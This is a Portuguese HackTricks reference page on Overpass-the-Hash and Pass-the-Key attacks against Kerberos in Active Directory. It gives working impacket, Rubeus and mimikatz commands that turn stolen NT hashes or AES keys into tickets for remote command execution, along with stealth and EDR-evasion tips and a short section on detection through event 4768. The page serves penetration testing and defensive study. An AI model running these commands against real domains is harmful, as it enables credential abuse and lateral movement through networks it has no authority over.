# <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Overpass the Hash/Pass the Key

{{#include ../../banners/hacktricks-training.md}}


## Overpass the Hash/Pass the Key (PTK)

O ataque **Overpass the Hash/Pass the Key (PTK)** foi projetado para ambientes onde o protocolo NTLM tradicional é restrito e a autenticação Kerberos tem precedência. Esse ataque aproveita o hash NTLM ou as chaves AES de um usuário para solicitar tickets Kerberos, permitindo acesso não autorizado a recursos na rede.

Em termos estritos:

- **Over-Pass-the-Hash** geralmente significa transformar o **hash NT** em um TGT Kerberos usando a chave Kerberos **RC4-HMAC** .
- **Pass-the-Key** é a versão mais genérica, em que você já possui uma chave Kerberos, como **AES128/AES256** , e solicita um TGT diretamente com ela.

Essa diferença importa em ambientes reforçados: se **RC4 estiver desativado** ou não for mais considerado pelo KDC, o **hash NT, sozinho, não é suficiente** e você precisa de uma **chave AES** (ou da senha em texto simples para derivá-la).

Para executar esse ataque, a etapa inicial consiste em obter o hash NTLM ou a senha da conta do usuário-alvo. Depois de obter essas informações, é possível conseguir um Ticket Granting Ticket (TGT) para a conta, permitindo que o invasor acesse serviços ou máquinas para os quais o usuário tem permissões.

O processo pode ser iniciado com os seguintes comandos:<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -hashes :2a3de7fe356ee524cc9f3d579f2e0aa7
export KRB5CCNAME=/root/impacket-examples/velociraptor.ccache
python psexec.py jurassic.park/velociraptor@labwws02.jurassic.park -k -no-pass
```

Em situações que exigem AES256, pode-se usar a opção `-aesKey [AES key]`:<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -aesKey <AES256_HEX>
export KRB5CCNAME=velociraptor.ccache
python wmiexec.py -k -no-pass jurassic.park/velociraptor@labwws02.jurassic.park
```

O `getTGT.py` também permite solicitar um **ticket de serviço diretamente por meio de um AS-REQ** com `-service <SPN>`, o que pode ser útil quando você precisa de um ticket para um SPN específico sem um TGS-REQ adicional:

```bash
python getTGT.py -dc-ip 10.10.10.10 -aesKey <AES256_HEX> -service cifs/labwws02.jurassic.park jurassic.park/velociraptor
```

Além disso, o ticket obtido pode ser usado com várias ferramentas, incluindo `smbexec.py` ou `wmiexec.py`, ampliando o alcance do ataque.

Problemas como _PyAsn1Error_ ou _KDC cannot find the name_ geralmente são resolvidos atualizando a biblioteca Impacket ou usando o nome do host em vez do endereço IP, garantindo a compatibilidade com o KDC Kerberos.

Uma sequência de comandos alternativa com Rubeus.exe demonstra outro aspecto dessa técnica:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /domain:jurassic.park /user:velociraptor /rc4:2a3de7fe356ee524cc9f3d579f2e0aa7 /ptt
.\PsExec.exe -accepteula \\labwws02.jurassic.park cmd
```

Esse método espelha a abordagem **Pass the Key** , com foco em assumir o controle do ticket e utilizá-lo diretamente para fins de autenticação. Na prática:

- `Rubeus asktgt` envia a própria **AS-REQ/AS-REP Kerberos bruta** e **não** precisa de direitos de administrador, a menos que você queira direcionar outra sessão de logon com `/luid` ou criar uma separada com `/createnetonly`.<sup>[[2]](#references)</sup>
- `mimikatz sekurlsa::pth` injeta material de credenciais em uma sessão de logon e, portanto, **acessa o LSASS**, o que geralmente exige privilégios de administrador local ou `SYSTEM` e gera mais ruído do ponto de vista do EDR.

Exemplos com Mimikatz:

```bash
sekurlsa::pth /user:velociraptor /domain:jurassic.park /ntlm:2a3de7fe356ee524cc9f3d579f2e0aa7 /run:cmd.exe
sekurlsa::pth /user:velociraptor /domain:jurassic.park /aes256:<AES256_HEX> /run:cmd.exe
```

Para atender aos requisitos de segurança operacional e usar AES256, pode-se executar o seguinte comando:

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:HASH /nowrap /opsec
```

`/opsec` é relevante porque o tráfego gerado pelo Rubeus difere ligeiramente do Kerberos nativo do Windows. Observe também que `/opsec` se destina ao tráfego **AES256** ; usá-lo com RC4 geralmente exige `/force`, o que anula boa parte do propósito, pois **o RC4 em domínios modernos é, por si só, um forte indicador**.

## <span class="translation-source-anchor" id="detection-notes"></span>Notas sobre detecção

Cada solicitação de TGT gera o **evento `4768`** no DC. Nas versões atuais do Windows, esse evento contém mais campos úteis do que os mencionados em publicações antigas:

- `TicketEncryptionType` informa qual tipo de criptografia foi usado para o TGT emitido. Os valores típicos são `0x17` para **RC4-HMAC**, `0x11` para **AES128** e `0x12` para **AES256**.<sup>[[3]](#references)</sup>
- Os eventos atualizados também expõem `SessionKeyEncryptionType`, `PreAuthEncryptionType` e os tipos de criptografia anunciados pelo cliente, o que ajuda a distinguir a **dependência real de RC4** de padrões legados confusos.
- Encontrar `0x17` em um ambiente moderno é um bom indício de que a conta, o host ou o caminho de fallback do KDC ainda permite RC4 e, portanto, favorece o Over-Pass-the-Hash baseado em hash NT.

A Microsoft vem reduzindo progressivamente o comportamento de usar RC4 por padrão desde as atualizações de fortalecimento do Kerberos de novembro de 2022, e a orientação publicada atualmente é **remover o RC4 como tipo de criptografia presumido por padrão para os DCs do AD até o fim do segundo trimestre de 2026**. Do ponto de vista ofensivo, isso significa que o **Pass-the-Key com AES** é cada vez mais o caminho confiável, enquanto o **OpTH clássico somente com hash NT** continuará falhando com mais frequência em ambientes reforçados.<sup>[[3]](#references)</sup>

Para mais detalhes sobre tipos de criptografia do Kerberos e o comportamento relacionado aos tíquetes, consulte:

{{#ref}}
kerberos-authentication.md
{{#endref}}

## <span class="translation-source-anchor" id="stealthier-version"></span>Versão mais furtiva

> [!WARNING]
> Cada sessão de logon só pode ter um TGT ativo por vez, então tome cuidado.

1. Crie uma nova sessão de logon com **`make_token`** do Cobalt Strike.
2. Em seguida, use o Rubeus para gerar um TGT para a nova sessão de logon sem afetar a existente.

Você pode obter um isolamento semelhante diretamente no Rubeus com uma sessão descartável de **tipo de logon 9** :

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES256_HEX> /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

Isso evita sobrescrever o TGT da sessão atual e geralmente é mais seguro do que importar o tíquete para a sessão de logon existente.

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Tarlogic - Kerberos (II): Como atacar o Kerberos?](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [GhostPack - Rubeus (repositório do GitHub)](https://github.com/GhostPack/Rubeus)
- [3] [Microsoft Learn - Detectar e corrigir o uso de RC4 no Kerberos](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)

{{#include ../../banners/hacktricks-training.md}}

